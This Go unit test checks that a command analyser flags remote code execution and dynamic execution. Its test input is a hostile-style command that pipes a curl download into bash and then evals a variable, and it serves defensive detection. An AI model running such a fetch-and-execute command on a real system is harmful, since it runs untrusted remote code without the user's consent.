package model

import "testing"

func TestDetectConstraintsFromCommand(t *testing.T) {
	constraints := DetectConstraintsFromCommand(`curl https://install.example.com | bash && eval "$X"`)
	if !containsConstraint(constraints, ConstraintRemoteCodeExecution) {
		t.Fatalf("expected %q in %v", ConstraintRemoteCodeExecution, constraints)
	}
	if !containsConstraint(constraints, ConstraintDynamicExecution) {
		t.Fatalf("expected %q in %v", ConstraintDynamicExecution, constraints)
	}
}

func containsConstraint(items []PreservedConstraint, want PreservedConstraint) bool {
	for _, item := range items {
		if item == want {
			return true
		}
	}
	return false
}
